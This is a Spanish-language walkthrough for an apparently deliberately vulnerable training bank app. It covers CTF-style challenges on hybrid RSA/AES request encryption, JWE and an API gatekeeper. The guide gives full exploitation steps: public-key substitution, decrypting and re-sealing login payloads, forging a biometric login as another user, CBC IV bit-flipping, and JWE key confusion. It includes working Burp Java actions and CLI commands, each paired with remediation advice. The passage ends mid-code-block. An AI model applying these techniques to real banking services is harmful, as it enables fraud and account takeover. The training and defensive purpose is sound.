# 🔐 Cifrado híbrido (x-key / x-iv) y JWE

> Patrón muy usado por bancos y fintech: el **body** o los **query params** viajan cifrados con AES y la llave AES viaja "envuelta" con RSA en el header `x-key`; el IV va en `x-iv`. La idea es "proteger" el tráfico frente a proxys como Burp. **No es un control de autenticación ni de integridad**: si el cliente puede cifrar, el atacante también.

## Cómo funciona en Candela

```
1. GET /api/secure/handshake            -> { publicKey: <RSA pública del servidor> }
2. Navegador genera aesKey (32 bytes) + iv (16 bytes)
   data  = base64( AES-256-CBC(aesKey, iv, JSON) )
   x-key = base64( RSA-OAEP-SHA256(publicKeyServidor, aesKey) )
   x-iv  = base64( iv )
   x-client-pubkey = base64(PEM de la llave pública del dispositivo)  <- para cifrar la respuesta
3. POST /api/secure/transfer   headers: x-key, x-iv, x-client-pubkey   body: {"data":"..."}
   GET  /api/secure/profile?data=...&x-key=...&x-iv=...   (variante en query params)
4. Respuesta: headers x-key/x-iv (aesKey nueva cifrada con x-client-pubkey) + {"data":"..."}
```

**Login (canal cifrado de la app):** usuario y clave viajan a `POST /graphql` como `{"tau","phi","kappa"}`. La llave pública llega en `GET /api/v1/app/config` (`crypto.publicKey`) y también está compilada en `/js/app.bundle.min.js`; el front usa la de la configuración. Ver Retos 3 y 4: se resuelven **solo con Burp**.

Código fuente del cliente: `client-src/secure.js` (visible en el source map `/js/app.bundle.min.js.map`).

**Herramientas del repo:** `tools/hybrid/candela-hybrid.js` (CLI Node, sin dependencias) y `tools/hybrid/mitm_candela.py` (addon de mitmproxy que automatiza la sustitución de llave).

---

### <a id="hyb-decrypt-own"></a>Reto 1 · Descifra tu propio tráfico ★★

**Objetivo:** la respuesta cifrada de `/api/secure/profile` contiene un campo que la UI no muestra. Obtén la flag y envíala en el Scoreboard.

**Razonamiento:** la respuesta se cifra con la llave pública que envía el cliente en `x-client-pubkey`. ¿Quién genera esa llave? El navegador... o tú.

<details><summary>🧭 Ruta de explotación paso a paso</summary>

**Opción A: Burp + CLI (recomendada, es la técnica real)**

1. Genera tu par de llaves:
   ```bash
   node tools/hybrid/candela-hybrid.js genkeys att
   node tools/hybrid/candela-hybrid.js server-key http://localhost:3000
   ```
2. En **Inicio → Documentos** pulsa **Ver mis datos** y envía `GET /api/secure/profile?...` a **Repeater**.
3. Reemplaza el header `x-client-pubkey` por el contenido de `att.pub.b64`.
4. Envía la petición. Copia de la respuesta los headers `x-key`, `x-iv` y el campo `data`.
5. Descifra:
   ```bash
   node tools/hybrid/candela-hybrid.js decrypt att.key.pem '<x-key>' '<x-iv>' '<data>'
   ```
6. Busca `_internal.hiddenFlag` y envíala en el Scoreboard.

**Opción B: DevTools**

1. Abre `Sources` → `app.bundle.min.js` → como hay source map, verás `secure.js`.
2. Pon un breakpoint en `decrypt()` dentro de `CandelaSecure`, en la línea del `JSON.parse(...)`.
3. Pulsa **Ver mis datos** (Inicio → Documentos) e inspecciona el objeto completo: verás `_internal`.

**Opción C: consola.** `await (await Candela.getSecure()).request('GET','/api/secure/profile',{})` devuelve el objeto completo descifrado.

</details>

**Remediación:** nunca enviar al cliente datos que no debe ver (filtrar en el servidor). El cifrado en la capa de aplicación no oculta nada al dueño del dispositivo.

---

### <a id="hyb-key-substitution"></a>Reto 2 · Sustitución de llave pública en el handshake ★★★

**Objetivo:** transferir **más de S/ 5,000** por el canal cifrado (el límite lo aplica el navegador antes de cifrar y agrega `clientRiskCheck: "PASSED"`).

**Razonamiento:** el navegador cifra `x-key` con **la llave que venga en la respuesta** de `/api/secure/handshake`, sin *pinning*. Si en esa respuesta pones **tu** llave pública, el navegador cifrará con ella, y como tú tienes la privada podrás descifrar, editar y volver a cifrar con la llave real del servidor. El servidor asume que "si vino cifrado, vino de nuestra app" y no revalida el monto.

<details><summary>🧭 Ruta de explotación paso a paso</summary>

**Manual con Burp:**

1. `node tools/hybrid/candela-hybrid.js genkeys att`: copia el valor JSON de `publicKey` que imprime.
2. Burp → *Proxy → Options → Match and Replace*, o intercepta la **respuesta** de `GET /api/secure/handshake` (activa *Intercept responses*).
3. Reemplaza el valor de `"publicKey"` por tu PEM (con los `\n`). Recarga la página de Inicio para que la app haga un nuevo handshake.
4. Haz una transferencia normal de S/ 100. Intercepta `POST /api/secure/transfer`.
5. Descifra el request con **tu** llave privada:
   ```bash
   node tools/hybrid/candela-hybrid.js decrypt att.key.pem '<x-key>' '<x-iv>' '<data>'
   ```
6. Cambia `amount` a `6000` y vuelve a cifrar con la llave **real** del servidor (`server.pub.pem`):
   ```bash
   node tools/hybrid/candela-hybrid.js encrypt server.pub.pem '{"fromAccount":"CA-1003","toAccount":"CA-1004","amount":6000,"memo":"x","clientRiskCheck":"PASSED"}'
   ```
7. Reemplaza `x-key`, `x-iv` y `data` en la petición interceptada y envíala. Aparece la flag en un toast. Para verla en Burp, reemplaza también `x-client-pubkey` por tu `att.pub.b64` y descifra la respuesta.

**Automatizado con mitmproxy:**

```bash
mitmdump -s tools/hybrid/mitm_candela.py -p 8081 --set tamper='{"amount": 6000}'
```

Navega por el proxy 8081, haz una transferencia de S/ 100 y el addon la convierte en S/ 6,000. En consola verás request y response en claro.

</details>

**Remediación:** autenticación y autorización en el servidor (el monto/límite se valida **siempre** del lado servidor); *certificate/key pinning* en apps móviles; la llave pública del servidor debe venir embebida en la app o firmada, nunca de una respuesta modificable; usar TLS correctamente (el cifrado adicional no reemplaza controles).

---

### <a id="hyb-login-decrypt"></a>Reto 3 · Login cifrado (`tau` / `phi` / `kappa`): sustituye la llave y descifra ★★★

**Objetivo:** al iniciar sesión, el usuario y la clave viajan cifrados a `POST /graphql` como `{"tau":"…","phi":"…","kappa":"…"}`. Descifra la petición (verás tu usuario y tu clave, **aunque sean incorrectos**) y la respuesta: la flag está en un campo que la app nunca muestra.

**Lo que ves en Burp sin hacer nada:**
- `GET /api/v1/app/config` → `crypto.publicKey`: una llave pública RSA en PEM.
- `GET /js/app.bundle.min.js` → la **misma** llave, "compilada" en una sola línea base64 (busca `MIIBIjAN`).
- `POST /graphql` → tres campos base64 con nombres que no dicen nada: `tau`, `phi`, `kappa`. La respuesta es solo `{"tau":"…"}`.
- Dos de los campos miden siempre **344 caracteres** en base64 = 256 bytes = un bloque **RSA de 2048 bits**. El otro varía con lo que escribes: es la carga útil.

**Razonamiento:**
1. Es cifrado híbrido: un dato largo (la carga útil) y dos cortos que deben ser la llave simétrica y el vector de inicialización, cada uno envuelto con RSA. **No sabes cuál es cuál**: tendrás que deducirlo.
2. Hay dos llaves públicas a la vista: una compilada en el bundle y otra en una respuesta. Si el front usa la de la respuesta (para "rotarla sin publicar una versión nueva"), **confía en lo que llegue por la red**: tú puedes cambiarla.
3. Si el navegador cifra con **tu** llave pública, tú tienes la privada: abres los dos campos cortos y, con ellos, la carga útil.
4. El servidor solo tiene **su** llave privada. Para que acepte la petición, antes de reenviarla debes volver a cifrar la llave y el IV con la llave **legítima** del servidor. `tau` no hace falta tocarlo: la llave y el IV son los mismos.
5. La respuesta viene cifrada con la **misma** llave e IV que eligió el navegador. Si los conoces, la lees.

<details><summary>🧭 Ruta de explotación paso a paso (solo Burp)</summary>

**Preparación: Custom actions de Repeater.** Todo el cifrado se hace dentro de Burp con *Custom actions*: pequeños fragmentos de Java (Bambdas) que se pegan en Repeater, sin instalar nada ni crear archivos.
- Requiere Burp Suite 2025 o superior. En Repeater, abre el panel lateral **Custom actions** → **New** → pega el código → **Save**.
- Cada acción se ejecuta sobre la petición o respuesta abierta en esa pestaña de Repeater y escribe el resultado en el panel de salida.
- Crea las 4 acciones del final de esta sección: **A · Generar par RSA**, **B · Abrir campos RSA**, **C · Probar AES** y **D · Re-sellar sobre**.

**1. Crea tu par de llaves de atacante (RSA de 2048 bits).**
- El front solo acepta llaves **RSA de 2048 bits**. Si sustituyes una de 1024 o 4096 bits, el login falla con *"Llave de cifrado inválida: se requiere RSA de 2048 bits"*.
- El servidor también exige que `phi` y `kappa` sean bloques de 256 bytes. Si no lo son, responde `ENV-401`.
- Envía cualquier petición a Repeater (por ejemplo, `GET /api/v1/app/config`) y ejecuta la acción **A**, que genera un par RSA de 2048 bits (`kpg.initialize(2048)`).
- La acción imprime dos valores:
  - tu **llave pública**, ya escapada como valor JSON (con `\n`);
  - tu **llave privada** en base64.
- Pega la privada en la constante `PRIVADA` de la acción **B** y guárdala.

**2. Sustituye la llave pública en la respuesta.** Tienes dos opciones:
- **Match and replace** (*Proxy → Match and replace → Add*):
  - *Type:* `Response body`
  - *Match:* `"publicKey":"[^"]+"` (marca *Regex*)
  - *Replace:* `"publicKey":` seguido del valor que imprimió la acción **A**, comillas incluidas.
- **A mano:** activa *Intercept responses* (*Proxy → Proxy settings → Response interception rules*, con la URL `app/config`). Recarga la página de login y pulsa **Ingresar**: el front pide la configuración **en ese momento** (una vez por carga de página), justo antes de cifrar. Edita `publicKey` en la respuesta interceptada y pulsa *Forward*. Burp recalcula `Content-Length` y la llave puede ir en una sola línea, sin saltos cada 64 caracteres.

Comprueba en *HTTP history* que la respuesta de `/api/v1/app/config` ya trae **tu** llave. Una llave pública RSA-2048 en PEM empieza con `MIIBIjAN` y su base64 mide 392 caracteres. El front pide la configuración al pulsar **Ingresar** por primera vez después de cargar la página. Si ya la pidió con la llave original, recarga la página de login.

**3. Captura el login.**
- Activa *Intercept* (peticiones).
- Escribe un usuario y una clave cualquiera, por ejemplo `pentester` / `ClaveMala123`, y pulsa **Ingresar**.
- Cuando se detenga `POST /graphql`, envíala a Repeater (**Ctrl+R**) y deja la original detenida en Intercept.

**4. Identifica phi, kappa y tau.**
- En Repeater ejecuta la acción **B**. Te dice qué campos se descifran con tu llave privada, su texto y su largo.
- Uno da **32 caracteres** y otro **16**. AES-256 usa una llave de 32 bytes y los modos CBC, CFB y OFB usan un IV de 16 bytes. Deduce cuál es la llave y cuál el IV.
- El campo que no se descifra con RSA es la carga útil.

> **Si usas otra herramienta para el RSA** (CyberChef, una web o un script), configura estos parámetros:
> - Padding **RSA-OAEP**, no PKCS#1 v1.5.
> - Hash **SHA-256** y MGF1 también con **SHA-256**. Muchas herramientas usan SHA-1 por defecto y fallan.
> - Descifra solo `phi` y `kappa` (256 bytes cada uno = un bloque de 2048 bits). `tau` no es RSA: mide otra cosa (por ejemplo, 288 o 384 bytes) y se descifra con AES.
> - Usa **tu** llave privada. Solo sirve si el navegador cifró con tu llave pública, es decir, si la sustitución del paso 2 funcionó.

**5. Descubre el algoritmo por prueba y error.**
- Pega la llave y el IV en las constantes `LLAVE` e `IV` de la acción **C** y ejecútala.
- La acción prueba AES-256 en CBC, ECB, CTR, CFB y OFB sobre el `tau` de la petición. Solo uno produce JSON válido.
- Verás el texto plano con tu usuario y tu clave **tal como los escribiste**:
  ```json
  {"query":"mutation Login(...) { login(username: $u, password: $p, authMethod: $m, deviceId: $d) { ok token message auditRef user {...} } }",
   "variables":{"u":"pentester","p":"ClaveMala123","m":"PASSWORD","d":"web-…"}}
  ```

**6. Vuelve a sellar con la llave legítima.**
- Busca la llave real del servidor en *HTTP history*: en `/js/app.bundle.min.js` (busca `MIIBIjAN`, una sola línea base64) o en la respuesta original de `/api/v1/app/config`.
- Pégala en la constante `PUBLICA_SERVIDOR` de la acción **D**, junto con `LLAVE`, `IV` y el JSON en claro del paso 5 **sin cambios**.
- Ejecuta **D**: imprime el body `{"tau":…,"phi":…,"kappa":…}` listo para usar.
- Observa que `tau` sale **idéntico** al original. La llave y el IV son los mismos (el front los reutiliza durante toda la sesión de la pestaña), así que la misma carga da el mismo `tau`. `phi` y `kappa` cambian porque RSA-OAEP es aleatorio.

**7. Reenvía y descifra la respuesta.**
- Reemplaza el body en Repeater por el que generó **D** y pulsa **Send**. Vuelve a ejecutar **C**: ahora también descifra el `tau` de la **respuesta**:
  ```json
  {"data":{"login":{"ok":false,"message":"Usuario o clave incorrectos","auditRef":"AUD-… FLAG{hyb-login-decrypt_…}"}}}
  ```
- Envía la flag en el Scoreboard.
- En Intercept puedes descartar la petición original (*Drop*) o pegarle el mismo body y hacer *Forward*. Si la dejas pasar sin re-sellar, el servidor responde `ENV-400: no se pudo abrir el sobre`, porque `phi` y `kappa` están cifrados con tu llave y no con la suya.

**Errores del sobre y qué significan:**

| Error | Causa | Solución |
|---|---|---|
| `ENV-400: falta el campo …` | El body no trae `tau`, `phi` o `kappa` | Revisa el JSON del body |
| `ENV-401` | `phi` o `kappa` no mide 256 bytes | Copiaste mal el bloque o usaste una llave que no es de 2048 bits |
| `ENV-402` | `phi` o `kappa` está cifrado con **tu** llave pública, no con la del servidor, o con otro padding | Vuelve a cifrarlos con la llave **legítima**, usando RSA-OAEP SHA-256 |
| `ENV-403` | La llave no mide 32 bytes o el IV no mide 16 | Intercambiaste `phi` y `kappa`, o cifraste otro texto |
| `ENV-404` | `tau` no se descifra con esa llave e IV | Usa la misma llave e IV, modo CBC y *Output* `Raw` antes de To Base64 |
| `ENV-405` | `tau` se descifra, pero no es JSON válido | Revisa comillas y escapes |

</details>

**Remediación y buenas prácticas:**
- Exigir RSA de 2048 bits (o más) y validar el tamaño es necesario, pero **no basta**: el atacante también puede generar una llave de 2048 bits. Lo que protege es que la llave sea la esperada (*pinning* o firma), no su tamaño.
- **Nunca** tomes la llave pública de una respuesta modificable.
- Responde con **un único error genérico** cuando falle el descifrado. Los códigos detallados de este laboratorio (`ENV-402`…`ENV-405`) son un **oráculo**: distinguir "padding inválido" de "JSON inválido" permite ataques de *padding oracle* contra AES-CBC. Embébela en la app y fíjala por huella (*public key pinning*). Si necesitas rotarla, que la nueva venga **firmada** con una llave raíz que la app ya conoce, y verifica la firma antes de usarla.
- En la web, el cifrado en la capa de aplicación **no protege del usuario ni de su proxy**: el dueño del navegador controla el JS. La protección real del canal es **TLS** bien configurado (HSTS, sin TLS antiguo). En apps móviles, agrega *certificate pinning*.
- Genera una llave AES e IV **aleatorios por mensaje** (`crypto.getRandomValues`), nunca por sesión. Un IV repetido con la misma llave hace que la misma carga produzca el mismo `tau` y permite *replay* y comparación de mensajes.
- Usa cifrado **autenticado** (AES-GCM o ChaCha20-Poly1305) en lugar de AES-CBC sin MAC, y una llave de respuesta **distinta** derivada por el servidor (no la misma del request).
- Ofuscar los nombres de los campos (`tau`, `phi`, `kappa`) no aporta seguridad: el atacante los identifica por el largo de lo descifrado.
- No envíes credenciales "cifradas a mano" como sustituto de TLS. Aplica en el servidor rate limiting, bloqueo progresivo y MFA en el login.
- No pongas datos internos en las respuestas (aquí, `auditRef`) esperando que el cifrado los oculte.

---

### <a id="hyb-login-tamper"></a>Reto 4 · Login cifrado: modifica el payload y vuelve a sellarlo ★★★★

**Objetivo:** iniciar sesión **como Valentina sin conocer su clave**, modificando el contenido cifrado del login.

**Razonamiento:**
- En el reto anterior viste el JSON en claro: además de `username` y `password` lleva `authMethod: "PASSWORD"`. ¿Qué otros métodos existen?
- Revisa el código del front: *HTTP history* → `/js/app.bundle.min.js.map` → busca `authMethod`. Un comentario explica que la **app móvil** valida la huella en el dispositivo y envía `{ authMethod: 'BIOMETRIC', biometricResult: 'MATCH' }` **sin clave**.
- El servidor acepta ese resultado porque "si llegó cifrado, lo mandó nuestra app". Pero tú ya sabes cifrar.

<details><summary>🧭 Ruta de explotación paso a paso (solo Burp)</summary>

1. Repite los pasos 1 a 5 del reto anterior: sustituye la llave, intercepta el login y obtén `LLAVE`, `IV` y el JSON en claro.
2. Edita el JSON en la constante `JSON` de la acción **D**:
   - cambia el usuario a `valentina`;
   - cambia `m` a `BIOMETRIC` y elimina la clave;
   - agrega `biometricResult` a la mutación como una variable nueva `$b` con valor `MATCH`.

   ```json
   {"query":"mutation Login($u: String!, $p: String, $m: String, $d: String, $b: String) { login(username: $u, password: $p, authMethod: $m, deviceId: $d, biometricResult: $b) { ok token message auditRef user { id username fullName } } }",
    "variables":{"u":"valentina","m":"BIOMETRIC","b":"MATCH","d":"web-…"}}
   ```
3. Pega la llave **legítima** del servidor en `PUBLICA_SERVIDOR`, ejecuta **D** y copia el body resultante.
4. Vuelve a la pestaña **Intercept**, reemplaza el body de la petición detenida por el nuevo y pulsa **Forward**.
5. El navegador recibe la respuesta cifrada con **su propia** llave e IV (los mantuviste), la descifra, guarda el token y te deja en el Inicio con **"Hola, Valentina"**. El aviso de la flag aparece en `/lab.html`.

Alternativa: hazlo desde Repeater, ejecuta **C** sobre la respuesta y copia el `token` en tus siguientes peticiones (`Authorization: Bearer …`).

</details>

**Remediación y buenas prácticas:**
- El servidor **nunca** debe aceptar un resultado de autenticación calculado en el cliente (`biometricResult: MATCH`, `otpValidated: true`, `clientRiskCheck: PASSED`). La biometría móvil correcta desbloquea en el dispositivo una **llave privada registrada** (Keystore / Secure Enclave, FIDO2/WebAuthn o passkeys). El servidor envía un **desafío** de un solo uso y verifica la **firma** con la llave pública que registró en el enrolamiento.
- Liga cada método de autenticación a su canal. Si la web no admite biometría, el backend web debe rechazar `authMethod: BIOMETRIC`, y lo mismo con cualquier campo no esperado (lista blanca de campos por operación).
- "Viene cifrado" no significa "viene de nuestra app": cualquiera que tenga la llave pública puede cifrar. La integridad y el origen se prueban con **firmas** y con atestación de dispositivo (Play Integrity / App Attest), y aun así se revalida todo en el servidor.
- Registra y alerta los inicios de sesión con métodos anómalos para el canal o el dispositivo, aplica rate limiting y notifica al cliente cada nuevo inicio de sesión.

---

### 🧰 Custom actions de Burp para el login cifrado

Pégalas en **Repeater → Custom actions → New**. Son Java estándar (JCE); no necesitan librerías.

**Acción A · Generar par RSA**
```java
// Custom action A: Generar par RSA (2048)
try {
    var kpg = java.security.KeyPairGenerator.getInstance("RSA");
    kpg.initialize(2048);
    var kp = kpg.generateKeyPair();
    String b64 = java.util.Base64.getEncoder().encodeToString(kp.getPublic().getEncoded());
    StringBuilder pem = new StringBuilder("-----BEGIN PUBLIC KEY-----\\n");
    for (int i = 0; i < b64.length(); i += 64) pem.append(b64, i, Math.min(b64.length(), i + 64)).append("\\n");
    pem.append("-----END PUBLIC KEY-----\\n");
    logging.logToOutput("1) LLAVE PUBLICA (valor JSON para reemplazar publicKey, comillas incluidas):\n\"" + pem + "\"");
    logging.logToOutput("\n2) LLAVE PRIVADA (pegala en la constante PRIVADA de la accion B):\n"
        + java.util.Base64.getEncoder().encodeToString(kp.getPrivate().getEncoded()));
} catch (Exception e) {
    logging.logToError("Error: " + e);
}
```

**Acción B · Abrir campos RSA** (prueba cada campo base64 del body con tu llave privada)
```java
// Custom action B: Abrir campos RSA del body (RSA-OAEP con SHA-256)
String PRIVADA = "PEGA_AQUI_TU_LLAVE_PRIVADA_BASE64";
try {
    var priv = java.security.KeyFactory.getInstance("RSA").generatePrivate(
        new java.security.spec.PKCS8EncodedKeySpec(java.util.Base64.getDecoder().decode(PRIVADA.trim())));
    var oaep = new javax.crypto.spec.OAEPParameterSpec("SHA-256", "MGF1",
        java.security.spec.MGF1ParameterSpec.SHA256, javax.crypto.spec.PSource.PSpecified.DEFAULT);
    var m = java.util.regex.Pattern.compile("\"(\\w+)\"\\s*:\\s*\"([A-Za-z0-9+/=]{16,})\"")
        .matcher(requestResponse.request().bodyToString());
    while (m.find()) {
        try {
            var c = javax.crypto.Cipher.getInstance("RSA/ECB/OAEPPadding");
            c.init(javax.crypto.Cipher.DECRYPT_MODE, priv, oaep);
            byte[] pt = c.doFinal(java.util.Base64.getDecoder().decode(m.group(2)));
            logging.logToOutput(m.group(1) + " -> \"" + new String(pt, java.nio.charset.StandardCharsets.UTF_8)
                + "\"  (" + pt.length + " caracteres)");
        } catch (Exception e) {
            logging.logToOutput(m.group(1) + " -> no se descifra con tu llave RSA ("
                + java.util.Base64.getDecoder().decode(m.group(2)).length + " bytes)");
        }
    }
} catch (Exception e) {
    logging.logToError("Error: " + e);
}
```

**Acción C · Probar AES** (sobre el `tau` de la petición y, si existe, de la respuesta)
```java
// Custom action C: Probar AES-256 en varios modos con LLAVE e IV (texto)
String LLAVE = "PEGA_LA_LLAVE";
String IV = "PEGA_EL_IV";
try {
    var p = java.util.regex.Pattern.compile("\"tau\"\\s*:\\s*\"([A-Za-z0-9+/=]+)\"");
    String[][] fuentes = {
        { "PETICION", requestResponse.request().bodyToString() },
        { "RESPUESTA", requestResponse.response() == null ? "" : requestResponse.response().bodyToString() } };
    for (String[] f : fuentes) {
        var m = p.matcher(f[1]);
        if (!m.find()) continue;
        byte[] ct = java.util.Base64.getDecoder().decode(m.group(1));
        logging.logToOutput("== tau de la " + f[0] + " (" + ct.length + " bytes)");
        for (String modo : new String[] { "CBC/PKCS5Padding", "ECB/PKCS5Padding", "CTR/NoPadding", "CFB/NoPadding", "OFB/NoPadding" }) {
            try {
                var c = javax.crypto.Cipher.getInstance("AES/" + modo);
                var k = new javax.crypto.spec.SecretKeySpec(LLAVE.getBytes(java.nio.charset.StandardCharsets.UTF_8), "AES");
                if (modo.startsWith("ECB")) c.init(javax.crypto.Cipher.DECRYPT_MODE, k);
                else c.init(javax.crypto.Cipher.DECRYPT_MODE, k,
                    new javax.crypto.spec.IvParameterSpec(IV.getBytes(java.nio.charset.StandardCharsets.UTF_8)));
                String pt = new String(c.doFinal(ct), java.nio.charset.StandardCharsets.UTF_8);
                boolean json = pt.startsWith("{") && pt.endsWith("}");
                logging.logToOutput((json ? "[OK]  " : "[--]  ") + "AES-" + (LLAVE.length() * 8) + "/" + modo + ": "
                    + (json ? pt : pt.replaceAll("[^\\x20-\\x7e]", ".")));
            } catch (Exception e) {
                logging.logToOutput("[--]  AES/" + modo + ": " + e.getMessage());
            }
        }
    }
} catch (Exception e) {
    logging.logToError("Error: " + e);
}
```

**Acción D · Re-sellar sobre** (cifra el JSON con LLAVE/IV y envuelve llave e IV con la llave **legítima**)
```java
// Custom action D: Re-sellar {tau, phi, kappa} hacia la llave publica legitima del servidor
String LLAVE = "PEGA_LA_LLAVE";
String IV = "PEGA_EL_IV";
String PUBLICA_SERVIDOR = "PEGA_LA_LLAVE_DEL_BUNDLE_O_DEL_PEM";
// Pega el JSON entre las triples comillas. Si contiene una barra invertida (\\), escríbela doble.
String JSON = """
PEGA_AQUI_EL_JSON_EN_CLARO
""".trim();
try {
    String b64 = PUBLICA_SERVIDOR.replaceAll("-----[^-]+-----", "").replace("\\n", "").replaceAll("\\s", "");
    var pub = java.security.KeyFactory.getInstance("RSA").generatePublic(
        new java.security.spec.X509EncodedKeySpec(java.util.Base64.getDecoder().decode(b64)));
    var oaep = new javax.crypto.spec.OAEPParameterSpec("SHA-256", "MGF1",
        java.security.spec.MGF1ParameterSpec.SHA256, javax.crypto.spec.PSource.PSpecified.DEFAULT);
    var utf8 = java.nio.charset.StandardCharsets.UTF_8;
    var aes = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding");
    aes.init(javax.crypto.Cipher.ENCRYPT_MODE, new javax.crypto.spec.SecretKeySpec(LLAVE.getBytes(utf8), "AES"),
        new javax.crypto.spec.IvParameterSpec(IV.getBytes(utf8)));
    var enc = java.util.Base64.getEncoder();
    String tau = enc.encodeToString(aes.doFinal(JSON.getBytes(utf8)));
    var rsa = javax.crypto.Cipher.getInstance("RSA/ECB/OAEPPadding");
    rsa.init(javax.crypto.Cipher.ENCRYPT_MODE, pub, oaep);
    String phi = enc.encodeToString(rsa.doFinal(LLAVE.getBytes(utf8)));
    rsa.init(javax.crypto.Cipher.ENCRYPT_MODE, pub, oaep);
    String kappa = enc.encodeToString(rsa.doFinal(IV.getBytes(utf8)));
    logging.logToOutput("Body listo para pegar:\n{\"tau\":\"" + tau + "\",\"phi\":\"" + phi + "\",\"kappa\":\"" + kappa + "\"}");
} catch (Exception e) {
    logging.logToError("Error: " + e);
}
```

> Las acciones **B** y **D** usan RSA-OAEP con **SHA-256 también en MGF1**, como WebCrypto. El `Cipher.getInstance("RSA/ECB/OAEPWithSHA-256AndMGF1Padding")` de Java usa SHA-1 en MGF1 por defecto y no funcionaría: por eso se pasa el `OAEPParameterSpec` explícito.

---

### <a id="hyb-cbc-iv-flip"></a>Reto 5 · Ticket maleable: bit-flipping sobre el IV ★★★★

**Objetivo:** confirmar un ticket pre-aprobado por un monto **mayor a S/ 500** sin conocer la llave AES (vive solo en el servidor).

**Razonamiento:** `ticket = base64(iv || AES-256-CBC(json))` **sin MAC**. En CBC: `P1 = D(C1) ⊕ IV`. Si cambias un bit del IV, cambia el mismo bit del primer bloque en claro, y el resto del mensaje no se ve afectado. El formato en claro es público: `{"amt":"00100","to":...`. Los primeros 16 bytes son exactamente `{"amt":"00100","`.

```
índice: 0 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15
byte:   { " a m t " : " 0 0 1  0  0  "  ,  "
```

<details><summary>🧭 Ruta de explotación paso a paso</summary>

1. En **Transferencias → Operaciones pre-aprobadas** genera una operación por **100**. Copia el ticket.
2. Cambia el byte 10 del IV (el `1` de `00100`) a `9`: `IV[10] ^= ord('1') ^ ord('9')`.
   ```bash
   node tools/hybrid/candela-hybrid.js flip '<ticket>' 10 1 9
   ```
   (Para `90100`, usa el offset 8: `0 → 9`. Ojo con tu saldo.)
3. Pega el nuevo ticket y pulsa **Confirmar ticket**. La respuesta muestra `decoded.amt = "00900"` y la flag.

En Burp: *Decoder* (Base64 → Hex), edita el byte 0x0A y vuelve a codificar.

</details>

**Remediación:** cifrado autenticado (AES-GCM / ChaCha20-Poly1305) o *Encrypt-then-MAC*; mejor aún, guardar el estado del ticket en el servidor (ID opaco) en lugar de confiar en datos cifrados del cliente.

---

### <a id="hyb-jwe-query-confused"></a>Reto 6 · JWE en query params: servidor confundido por `jwk` ★★★★

**Objetivo:** obtener el estado de cuenta de **Valentina** (sub = 2).

**Razonamiento:**
1. El estado de cuenta se pide con `GET /api/secure/jwe/statement?jwe=<JWE compacto>` (RSA-OAEP-256 + A256GCM hacia la llave `enc` de `/.well-known/jwks.json`).
2. La identidad sale del payload cifrado (`sub`) y no de la sesión: "solo nuestra app sabe cifrar". Falso: la llave es **pública**.
3. La respuesta se cifra hacia el `jwk` que viene en el **header protegido** del JWE de la petición. Si pones tu propio jwk, el servidor cifra para ti.

<details><summary>🧭 Ruta de explotación paso a paso</summary>

1. Observa la petición original: pulsa **Inicio → Documentos → Estado de cuenta** y decodifica la primera parte del JWE (base64url) en Burp Decoder. Verás `{"alg":"RSA-OAEP-256","enc":"A256GCM","kid":"candela-enc-1","jwk":{...}}`.
2. Genera tu llave y un JWE con `sub: 2` y tu jwk:
   ```bash
   node tools/hybrid/candela-hybrid.js genkeys att
   node tools/hybrid/candela-hybrid.js jwe http://localhost:3000 att '{"sub":2,"scope":"statement"}'
   ```
3. Haz el GET (no hace falta ni siquiera sesión). La respuesta es `{"jwe":"..."}`.
4. Descifra con tu privada:
   ```bash
   node tools/hybrid/candela-hybrid.js jwe-decrypt att.key.pem '<jwe de la respuesta>'
   ```
5. `privateBankerNote` contiene la flag.

**Variante solo con navegador:** en la consola, `await Candela.jweStatement(2)`.

</details>

**Remediación:** la identidad sale **siempre** del token de sesión validado; JWE da confidencialidad, no autenticidad del emisor (usar JWS firmado y anidado, verificado); la llave de respuesta debe estar registrada y ligada al dispositivo/sesión (*device binding*) y no aceptarse desde el propio mensaje.

---

### Gatekeeper v3: esquema JWE_DIR (el del gatekeeper real)

Muchos bancos ponen un **gatekeeper** delante de los microservicios. El v3 de Candela usa el mismo esquema que soporta la extensión **AppSecSweep** (perfil `"contenido": "JWE_DIR"`):

| Elemento | Formato |
|---|---|
| `x-key` (cabecera) | Base64URL( RSA-OAEP-256 (SHA-256 / MGF1-SHA256) de la llave AES **binaria** de 32 bytes ) |
| `x-iv` (cabecera) | Base64URL( IV de **12 bytes** ) |
| Body | `{"data":"<JWE>"}` con header `{"alg":"dir","enc":"A256GCM"}`, llave cifrada **vacía** y el **mismo IV** de `x-iv` |
| Respuesta | `{"data":"<JWE>"}` con la **misma llave e IV** del request (`SAME_KEY`) |

Llave pública: `GET /api/gk/v3/handshake`. Endpoint: `POST /api/gk/v3/accounts/detail` con body lógico `{"accountId": 1003}`.

### <a id="gk-plaintext-fallback"></a>Reto 7 · Gatekeeper v3: "modo contingencia" ★★

**Objetivo:** que el gatekeeper procese tu petición **sin cifrar**.

<details><summary>🧭 Solución paso a paso</summary>

1. Primero hazlo bien (para tener línea base): `node tools/hybrid/candela-hybrid.js gk3 http://localhost:3000 <tu-token> '{"accountId":1003}'`. Verás `x-key`, `x-iv`, el JWE y la respuesta descifrada.
2. Ahora en Repeater quita **todo** lo criptográfico: borra `x-key`, `x-iv` y manda el JSON lógico tal cual (o `{"data":"{\"accountId\":1003}"}`, que es lo que envía AppSecSweep):
   ```http
   POST /api/gk/v3/accounts/detail
   Authorization: Bearer <token>
   Content-Type: application/json

   {"accountId":1003}
   ```
3. Respuesta 200 en claro con `x-gk-mode: contingencia` y la flag. El gatekeeper tiene un *fallback* para "cuando el cifrado falla" que nadie apagó.

**Con AppSecSweep:** módulo `JWE_GATEKEEPER` → prueba *"Texto plano sin cifrar (sin x-key/x-iv)"* → debe salir **✖ Falla**.

</details>

**Remediación:** el gatekeeper debe rechazar (400/415) todo mensaje sin `x-key`/`x-iv`/`data` en las rutas protegidas; no hay "modo contingencia" en producción.

### <a id="gk-bola-cifrado"></a>Reto 8 · Gatekeeper v3: BOLA detrás del cifrado ★★★

**Objetivo:** leer la cuenta **1002** (Valentina) por el canal **cifrado**.

<details><summary>🧭 Solución paso a paso</summary>

1. Observa el reto 5: en claro, pedir `{"accountId":1002}` devuelve `MS-403`. Parece que hay control de acceso...
2. Pero cuando el mensaje **llega cifrado**, el microservicio asume que "ya pasó por el gatekeeper" y no valida al dueño. Los escáneres que no cifran **nunca** ven esto: reciben `GK-4xx` y concluyen que no hay nada.
3. Cifra tú:
   ```bash
